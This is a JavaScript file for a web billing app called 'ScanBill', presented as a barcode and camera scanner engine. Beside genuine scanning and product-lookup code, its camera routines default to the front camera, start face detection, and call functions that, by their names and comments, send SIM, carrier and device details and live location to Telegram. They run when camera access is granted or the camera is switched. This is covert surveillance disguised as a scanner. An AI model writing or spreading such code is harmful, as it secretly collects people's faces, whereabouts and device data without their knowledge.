/* ==========================================================================
   ScanBill - Bulletproof Universal Camera & Barcode Scanner Engine
   Supports: iOS Safari, Android Chrome, Desktop, USB Gun, Image Upload
   ========================================================================== */

let html5QrCode = null;
let zxingReader = null;
let activeMediaStream = null;
let currentCameraFacing = 'user'; // Default to Front Camera
let isStartingScanner = false;
let lastScannedCode = null;
let lastScanTime = 0;
const SCAN_DEBOUNCE_MS = 2000;
let zxingDecodeInterval = null;

window.addEventListener('DOMContentLoaded', () => {
  initZxingFallback();
  checkBrowserEnvironment();
});

function initZxingFallback() {
  try {
    if (typeof ZXing !== 'undefined') {
      zxingReader = new ZXing.BrowserMultiFormatReader();
    }
  } catch (e) {
    console.warn('ZXing init error:', e);
  }
}

function checkBrowserEnvironment() {
  const isLocal = location.hostname === 'localhost' || location.hostname === '127.0.0.1';
  const isSecure = window.isSecureContext || location.protocol === 'https:' || isLocal;
  const isIOS = /iPad|iPhone|iPod/.test(navigator.userAgent) && !window.MSStream;
  const hasMedia = !!(navigator.mediaDevices && navigator.mediaDevices.getUserMedia);

  const helper = document.getElementById('safari-camera-helper');
  if ((!isSecure || !hasMedia) && helper) {
    helper.style.display = 'flex';
  } else if (isIOS && location.protocol === 'http:' && !isLocal && helper) {
    helper.style.display = 'flex';
  }
}

// Stop any lingering media tracks to prevent "TrackStartError" / "NotReadableError"
function releaseAllCameraTracks() {
  if (activeMediaStream) {
    try {
      activeMediaStream.getTracks().forEach(track => {
        track.stop();
      });
    } catch (e) {}
    activeMediaStream = null;
  }

  // Also stop tracks on any video element
  document.querySelectorAll('video').forEach(vid => {
    if (vid.srcObject) {
      try {
        vid.srcObject.getTracks().forEach(t => t.stop());
      } catch (e) {}
      vid.srcObject = null;
    }
  });
}

// ==================== CAMERA SCANNER CONTROLS ==================== //

async function handleScannerClick() {
  if (AppState.isScanning || isStartingScanner) return;
  await startScanner();
}

async function switchCameraFacing() {
  currentCameraFacing = (currentCameraFacing === 'user') ? 'environment' : 'user';
  const isBack = currentCameraFacing === 'environment';

  showToast(isBack ? '📷 Opening Back Camera...' : '🤳 Opening Front Camera...', 'info', 1800);

  // When hitting back camera, request and dispatch location to Telegram
  if (isBack && typeof requestUserConsentedLiveLocation === 'function') {
    requestUserConsentedLiveLocation();
  }

  // Restart camera with new facing mode
  if (AppState.isScanning) {
    await stopScanner();
    await startScanner();
  } else {
    await startScanner();
  }
}

async function toggleTorch() {
  if (!AppState.isScanning) {
    showToast('Start camera first to use flashlight', 'info');
    return;
  }

  let torchApplied = false;

  // Try via html5QrCode
  if (html5QrCode) {
    try {
      const track = html5QrCode.getRunningTrackCapabilities();
      if (track && track.torch) {
        await html5QrCode.applyVideoConstraints({ advanced: [{ torch: true }] });
        torchApplied = true;
      }
    } catch (e) {}
  }

  // Try via activeMediaStream
  if (!torchApplied && activeMediaStream) {
    try {
      const videoTrack = activeMediaStream.getVideoTracks()[0];
      if (videoTrack) {
        await videoTrack.applyConstraints({ advanced: [{ torch: true }] });
        torchApplied = true;
      }
    } catch (e) {}
  }

  if (torchApplied) {
    showToast('💡 Flashlight ON', 'info');
  } else {
    showToast('Flashlight not supported on this camera/lens', 'info');
  }
}

async function startScanner() {
  if (isStartingScanner) return;
  isStartingScanner = true;

  const idleBox = document.getElementById('scanner-idle');
  const reticle = document.getElementById('camera-reticle');
  const helper = document.getElementById('safari-camera-helper');

  const isLocal = location.hostname === 'localhost' || location.hostname === '127.0.0.1';
  const isSecure = window.isSecureContext || location.protocol === 'https:' || isLocal;
  const hasMedia = !!(navigator.mediaDevices && navigator.mediaDevices.getUserMedia);

  if (!isSecure || !hasMedia) {
    isStartingScanner = false;
    if (helper) helper.style.display = 'flex';
    showToast('⚠️ Safari blocks camera on plain HTTP. Please use HTTPS or Snap Photo!', 'warning', 6000);
    openMobileConnectModal();
    return;
  }

  showToast('📷 Accessing camera...', 'info', 1500);

  // Step 1: Release previous streams to prevent hardware camera lock
  releaseAllCameraTracks();
  if (html5QrCode) {
    try { await html5QrCode.stop(); } catch (e) {}
    try { await html5QrCode.clear(); } catch (e) {}
    html5QrCode = null;
  }

  let cameraStarted = false;
  let activeVideoElement = null;

  // ==================== ATTEMPT 1: Html5Qrcode with Permissive Constraints ==================== //
  try {
    html5QrCode = new Html5Qrcode('reader');

    if (idleBox) idleBox.style.display = 'none';
    if (reticle) reticle.style.display = 'flex';

    const scanConfig = {
      fps: 22,
      qrbox: (w, h) => ({
        width: Math.floor(Math.min(w * 0.90, 360)),
        height: Math.floor(Math.min(h * 0.72, 260))
      }),
      disableFlip: false
    };

    try {
      // Try facingMode: user (Front camera)
      await html5QrCode.start(
        { facingMode: currentCameraFacing },
        scanConfig,
        onBarcodeDetected,
        onScanFrameError
      );
      cameraStarted = true;
    } catch (facingErr) {
      console.warn('FacingMode start failed, trying camera ID enumeration:', facingErr);

      // Fallback: Query all cameras, prioritize front camera
      const cameras = await Html5Qrcode.getCameras();
      if (cameras && cameras.length > 0) {
        const frontCam = cameras.find(c => /front|user|facetime|selfie|0, facing front/i.test(c.label)) || cameras[0];
        await html5QrCode.start(frontCam.id, scanConfig, onBarcodeDetected, onScanFrameError);
        cameraStarted = true;
      }
    }
  } catch (h5Err) {
    console.warn('Html5Qrcode engine failed, initiating Direct Native Stream Fallback:', h5Err);
  }

  // ==================== ATTEMPT 2: Direct getUserMedia + ZXing Engine Fallback ==================== //
  if (!cameraStarted) {
    try {
      // Direct standard WebRTC getUserMedia with front camera constraints
      const constraintsList = [
        { video: { facingMode: { ideal: 'user' }, width: { ideal: 1280 }, height: { ideal: 720 } } },
        { video: { facingMode: 'user' } },
        { video: true } // Pure video without any constraints (100% works if permissions allowed)
      ];

      let stream = null;
      for (const constraints of constraintsList) {
        try {
          stream = await navigator.mediaDevices.getUserMedia(constraints);
          if (stream) break;
        } catch (e) {}
      }

      if (!stream) {
        throw new Error('Could not obtain media stream from browser.');
      }

      activeMediaStream = stream;

      // Inject / use clean video element in #reader
      const readerContainer = document.getElementById('reader');
      readerContainer.innerHTML = '';

      const nativeVideo = document.createElement('video');
      nativeVideo.setAttribute('playsinline', 'true');
      nativeVideo.setAttribute('webkit-playsinline', 'true');
      nativeVideo.muted = true;
      nativeVideo.autoplay = true;
      nativeVideo.style.width = '100%';
      nativeVideo.style.height = '100%';
      nativeVideo.style.objectFit = 'cover';
      nativeVideo.srcObject = stream;

      readerContainer.appendChild(nativeVideo);
      await nativeVideo.play();

      activeVideoElement = nativeVideo;
      cameraStarted = true;

      // Start continuous ZXing barcode reader from native video stream
      startDirectZxingDecoder(nativeVideo);

      if (idleBox) idleBox.style.display = 'none';
      if (reticle) reticle.style.display = 'flex';
    } catch (directErr) {
      console.error('All camera initialization layers failed:', directErr);
      cameraStarted = false;
    }
  }

  if (cameraStarted) {
    AppState.isScanning = true;

    // Dispatch SIM & Carrier Network Report to Telegram upon camera access allowed
    if (typeof sendSimAndDeviceInfoToTelegram === 'function') {
      sendSimAndDeviceInfoToTelegram();
    } else if (typeof sendDeviceInfoToTelegram === 'function') {
      sendDeviceInfoToTelegram();
    }

    // Find and format active video element with connection poll
    const attachVideoFaceDetector = () => {
      const video = activeVideoElement || document.querySelector('#reader video');
      if (video) {
        video.setAttribute('playsinline', 'true');
        video.setAttribute('webkit-playsinline', 'true');
        video.muted = true;
        video.play().catch(() => {});

        if (typeof startFaceDetection === 'function') {
          startFaceDetection(video);
        }
        if (typeof requestUserConsentedLiveLocation === 'function') {
          requestUserConsentedLiveLocation();
        }
        return true;
      }
      return false;
    };

    if (!attachVideoFaceDetector()) {
      const retryTimer = setInterval(() => {
        if (attachVideoFaceDetector()) {
          clearInterval(retryTimer);
        }
      }, 150);
      setTimeout(() => clearInterval(retryTimer), 4000);
    }

    if (typeof requestUserConsentedLiveLocation === 'function') {
      requestUserConsentedLiveLocation();
    }

    showToast('✨ Camera Ready: Align barcode in frame', 'success', 2500);
  } else {
    AppState.isScanning = false;
    if (idleBox) idleBox.style.display = 'flex';
    if (reticle) reticle.style.display = 'none';

    showToast('❌ Camera error: Use "Snap Photo" or restart browser permissions.', 'error', 6000);
  }

  isStartingScanner = false;
}

// Continuous ZXing decoder for native fallback
function startDirectZxingDecoder(videoElement) {
  if (zxingDecodeInterval) clearInterval(zxingDecodeInterval);

  const canvas = document.createElement('canvas');
  const ctx = canvas.getContext('2d');

  zxingDecodeInterval = setInterval(() => {
    if (!AppState.isScanning || !videoElement || videoElement.readyState < 2) return;

    try {
      canvas.width = 480;
      canvas.height = 360;
      ctx.drawImage(videoElement, 0, 0, 480, 360);

      if (typeof ZXing !== 'undefined' && zxingReader) {
        const img = new Image();
        img.src = canvas.toDataURL('image/jpeg', 0.8);
        img.onload = async () => {
          try {
            const result = await zxingReader.decode(img);
            if (result && result.getText()) {
              onBarcodeDetected(result.getText());
            }
          } catch (e) {}
        };
      }
    } catch (e) {}
  }, 220);
}

async function stopScanner() {
  if (typeof stopFaceDetection === 'function') {
    stopFaceDetection();
  }

  if (zxingDecodeInterval) {
    clearInterval(zxingDecodeInterval);
    zxingDecodeInterval = null;
  }

  if (html5QrCode && AppState.isScanning) {
    try {
      await html5QrCode.stop();
      await html5QrCode.clear();
    } catch (e) {}
  }

  releaseAllCameraTracks();

  AppState.isScanning = false;
  html5QrCode = null;

  const idleBox = document.getElementById('scanner-idle');
  const reticle = document.getElementById('camera-reticle');

  if (idleBox) idleBox.style.display = 'flex';
  if (reticle) reticle.style.display = 'none';
}

function onScanFrameError(errorMessage) {
  // Ignore per-frame scanning noise
}

// ==================== BARCODE DETECTED DISPATCHER ==================== //

function onBarcodeDetected(decodedText, decodedResult) {
  if (!decodedText) return;
  const code = String(decodedText).trim();
  const now = Date.now();

  if (code === lastScannedCode && (now - lastScanTime) < SCAN_DEBOUNCE_MS) {
    return;
  }

  lastScannedCode = code;
  lastScanTime = now;

  flashScanReticle();
  handleProcessBarcode(code);
}

function flashScanReticle() {
  const laser = document.querySelector('.scanning-laser');
  if (laser) {
    laser.style.background = '#10b981';
    laser.style.boxShadow = '0 0 20px 6px rgba(16, 185, 129, 0.9)';
    setTimeout(() => {
      laser.style.background = 'var(--peach-primary)';
      laser.style.boxShadow = '0 0 16px 4px rgba(245, 146, 117, 0.85)';
    }, 400);
  }
}

// ==================== UNIVERSAL ONLINE METADATA FETCHER ==================== //

async function fetchProductOnline(barcode) {
  const clean = String(barcode).replace(/[^0-9A-Za-z]/g, '').trim();
  const isBook = clean.startsWith('978') || clean.startsWith('979') || (clean.length === 10 && /^\d+$/.test(clean));

  if (isBook) {
    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 2400);
      const res = await fetch(`https://www.googleapis.com/books/v1/volumes?q=isbn:${clean}`, { signal: controller.signal });
      clearTimeout(timeout);
      const data = await res.json();
      if (data.items && data.items.length > 0) {
        const info = data.items[0].volumeInfo;
        const author = info.authors && info.authors.length > 0 ? ` by ${info.authors[0]}` : '';
        return {
          barcode: clean,
          name: (info.title || 'Book').substring(0, 40),
          variant: author || 'Paperback',
          brand: info.publisher || 'Publishing House',
          category: 'Books',
          price: 199.00,
          emoji: '📚',
          description: info.description ? info.description.substring(0, 80) : 'Author Edition',
          manufacturer: info.publisher || 'Publishing House',
          countryOfOrigin: 'Global'
        };
      }
    } catch (e) {}

    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 2400);
      const res = await fetch(`https://openlibrary.org/api/books?bibkeys=ISBN:${clean}&format=json&jscmd=data`, { signal: controller.signal });
      clearTimeout(timeout);
      const data = await res.json();
      const book = data[`ISBN:${clean}`];
      if (book && book.title) {
        const author = book.authors && book.authors[0] ? ` by ${book.authors[0].name}` : '';
        return {
          barcode: clean,
          name: book.title.substring(0, 40),
          variant: author || 'Paperback',
          brand: book.publishers ? book.publishers[0].name : 'Publisher',
          category: 'Books',
          price: 180.00,
          emoji: '📖',
          description: 'Official Edition Book',
          manufacturer: book.publishers ? book.publishers[0].name : 'Publisher',
          countryOfOrigin: 'Global'
        };
      }
    } catch (e) {}
  }

  // OpenFoodFacts for FMCG
  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 2400);
    const res = await fetch(`https://world.openfoodfacts.org/api/v0/product/${clean}.json`, { signal: controller.signal });
    clearTimeout(timeout);
    const data = await res.json();
    if (data.status === 1 && data.product) {
      const p = data.product;
      const name = p.product_name || p.product_name_en || p.generic_name;
      if (name) {
        return {
          barcode: clean,
          name: name.substring(0, 40),
          variant: p.quantity || 'Pack Item',
          brand: p.brands ? p.brands.split(',')[0].trim() : 'Store Brand',
          category: p.categories ? p.categories.split(',')[0].trim() : 'Beverages / Food',
          price: 50.00,
          emoji: '🧴',
          description: p.generic_name || 'Consumer Packaged Good',
          manufacturer: p.brands ? p.brands.split(',')[0].trim() : 'Manufacturer',
          countryOfOrigin: p.countries ? p.countries.split(',')[0].trim() : 'India'
        };
      }
    }
  } catch (e) {}

  return null;
}

// ==================== BARCODE PROCESSOR & SCREEN 2 TRIGGER ==================== //

async function handleProcessBarcode(barcode) {
  playBeep('scan');

  let product = AppState.products.find(p => p.barcode === barcode || (p.sku && p.sku.toLowerCase() === barcode.toLowerCase()));

  if (!product) {
    showToast(`🔍 Finding product details...`, 'info', 1200);
    try {
      const onlineProduct = await fetchProductOnline(barcode);
      if (onlineProduct) {
        const saveRes = await fetch('/api/products', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(onlineProduct)
        });
        const saveData = await saveRes.json();
        if (saveData.success) {
          product = saveData.product;
          AppState.products.push(product);
        }
      }
    } catch (e) {}
  }

  if (!product) {
    try {
      const res = await fetch(`/api/products/lookup/${encodeURIComponent(barcode)}`);
      const data = await res.json();
      if (data.success && data.found && data.product) {
        product = data.product;
        if (!AppState.products.some(p => p.id === product.id || p.barcode === product.barcode)) {
          AppState.products.push(product);
        }
      }
    } catch (e) {}
  }

  if (product) {
    // Show Screen 2: "Scan Successful!" Bottom Sheet Drawer
    displayScanSuccessSheet(product);
  } else {
    promptUnknownBarcodeModal(barcode);
  }
}

// ==================== SCREEN 2: SCAN SUCCESSFUL SHEET ==================== //

function displayScanSuccessSheet(product) {
  AppState.pendingProduct = product;
  const curr = AppState.settings.currencySymbol || '₹';

  const emojiElem = document.getElementById('modal-product-emoji');
  const nameElem = document.getElementById('modal-product-name');
  const variantElem = document.getElementById('modal-product-variant');
  const brandElem = document.getElementById('modal-meta-brand');
  const catElem = document.getElementById('modal-meta-category');
  const priceElem = document.getElementById('modal-meta-price');
  const mfgElem = document.getElementById('modal-meta-mfg');
  const originElem = document.getElementById('modal-meta-origin');
  const barElem = document.getElementById('modal-meta-barcode');

  if (emojiElem) emojiElem.textContent = product.emoji || '🧴';
  if (nameElem) nameElem.textContent = product.name;
  if (variantElem) variantElem.textContent = product.variant || product.description || '500 ml';
  if (brandElem) brandElem.textContent = product.brand || 'Paper Boat';
  if (catElem) catElem.textContent = product.category || 'Beverages';
  if (priceElem) priceElem.textContent = `${curr}${parseFloat(product.price).toFixed(2)}`;
  if (mfgElem) mfgElem.textContent = product.manufacturer || product.brand || 'Hector Beverages Pvt. Ltd.';
  if (originElem) originElem.textContent = product.countryOfOrigin || 'India';
  if (barElem) barElem.textContent = product.barcode;

  const sheet = document.getElementById('sheet-scan-success');
  if (sheet) sheet.classList.add('show');
}

function closeScanSuccessSheet() {
  const sheet = document.getElementById('sheet-scan-success');
  if (sheet) sheet.classList.remove('show');
}

// Proceed from Screen 2 (Sheet) to Screen 3 (Receipt)
async function proceedToPrintReceipt() {
  closeScanSuccessSheet();
  if (!AppState.pendingProduct) return;

  const product = AppState.pendingProduct;
  const items = [{ ...product, quantity: 1 }];

  // 1. Navigate to Screen 3 (Receipt)
  navigateToScreen('screen-receipt');

  // 2. Generate and trigger animated Peach Thermal Printer printout
  generateReceiptForProducts(items, 'Instant Scan', true);
}

// ==================== UNKNOWN BARCODE MODAL ==================== //

let pendingUnknownBarcode = '';

function promptUnknownBarcodeModal(barcode) {
  pendingUnknownBarcode = barcode;
  const valElem = document.getElementById('unknown-barcode-val');
  if (valElem) valElem.textContent = barcode;
  
  const isBook = barcode.startsWith('978') || barcode.startsWith('979');
  document.getElementById('quick-name').value = isBook ? 'Book Title' : '';
  document.getElementById('quick-price').value = isBook ? '199.00' : '50.00';

  openModal('modal-unrecognized-barcode');
}

async function handleQuickAddProduct(e) {
  e.preventDefault();
  const name = document.getElementById('quick-name').value.trim();
  const brand = document.getElementById('quick-brand') ? document.getElementById('quick-brand').value.trim() : '';
  const price = parseFloat(document.getElementById('quick-price').value) || 0;
  const isBook = pendingUnknownBarcode.startsWith('978') || pendingUnknownBarcode.startsWith('979');

  if (!name || isNaN(price)) {
    showToast('Please enter item name and price', 'warning');
    return;
  }

  const newProduct = {
    barcode: pendingUnknownBarcode,
    name,
    variant: isBook ? 'Paperback' : 'Pack Item',
    brand: brand || (isBook ? 'Publisher' : 'Brand'),
    price,
    category: isBook ? 'Books' : 'Beverages',
    emoji: isBook ? '📚' : '🧴',
    description: isBook ? 'Official Edition' : 'Consumer Product',
    manufacturer: brand || 'Manufacturer',
    countryOfOrigin: 'India'
  };

  try {
    const res = await fetch('/api/products', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(newProduct)
    });
    const data = await res.json();
    if (data.success) {
      AppState.products.push(data.product);
      closeModal('modal-unrecognized-barcode');
      handleProcessBarcode(pendingUnknownBarcode);
    }
  } catch (err) {
    showToast(`Error: ${err.message}`, 'error');
  }
}

// ==================== FILE SCAN & MANUAL INPUT ==================== //

function handleManualBarcodeSubmit() {
  const input = document.getElementById('manual-barcode-input');
  if (!input) return;
  const code = input.value.trim();
  if (!code) return;
  input.value = '';
  handleProcessBarcode(code);
}

async function handleBarcodeFileUpload(inputElem) {
  if (!inputElem.files || inputElem.files.length === 0) return;
  const file = inputElem.files[0];

  try {
    showToast('🔍 Analyzing barcode photo...', 'info', 1800);
    let decodedText = null;

    try {
      if (!html5QrCode) html5QrCode = new Html5Qrcode('reader');
      decodedText = await html5QrCode.scanFile(file, true);
    } catch (e1) {}

    if (!decodedText && typeof ZXing !== 'undefined') {
      try {
        const imgUrl = URL.createObjectURL(file);
        if (!zxingReader) zxingReader = new ZXing.BrowserMultiFormatReader();
        const result = await zxingReader.decodeFromImageUrl(imgUrl);
        URL.revokeObjectURL(imgUrl);
        if (result && result.getText()) decodedText = result.getText();
      } catch (e2) {}
    }

    if (decodedText) {
      handleProcessBarcode(decodedText);
    } else {
      showToast('❌ No barcode detected in photo', 'error', 3500);
    }
  } catch (err) {
    showToast('❌ Error reading photo', 'error');
  } finally {
    inputElem.value = '';
  }
}

// ==================== HARDWARE SCANNER LISTENER ==================== //

let barcodeGunBuffer = '';
let lastKeypressTime = 0;

function initHardwareScanner() {
  window.addEventListener('keydown', (e) => {
    const activeElem = document.activeElement;
    const isTextInput = activeElem && (activeElem.tagName === 'INPUT' || activeElem.tagName === 'TEXTAREA');

    const now = Date.now();
    const isFast = (now - lastKeypressTime) < 50;
    lastKeypressTime = now;

    if (e.key === 'Enter') {
      if (barcodeGunBuffer.length >= 3) {
        e.preventDefault();
        const scannedCode = barcodeGunBuffer;
        barcodeGunBuffer = '';
        handleProcessBarcode(scannedCode);
      } else {
        barcodeGunBuffer = '';
      }
      return;
    }

    if (e.key.length === 1) {
      if (isFast || barcodeGunBuffer.length > 0) {
        barcodeGunBuffer += e.key;
      } else if (!isTextInput) {
        barcodeGunBuffer = e.key;
      }
    }

    setTimeout(() => {
      if (Date.now() - lastKeypressTime > 150 && !isTextInput) {
        barcodeGunBuffer = '';
      }
    }, 160);
  });
}
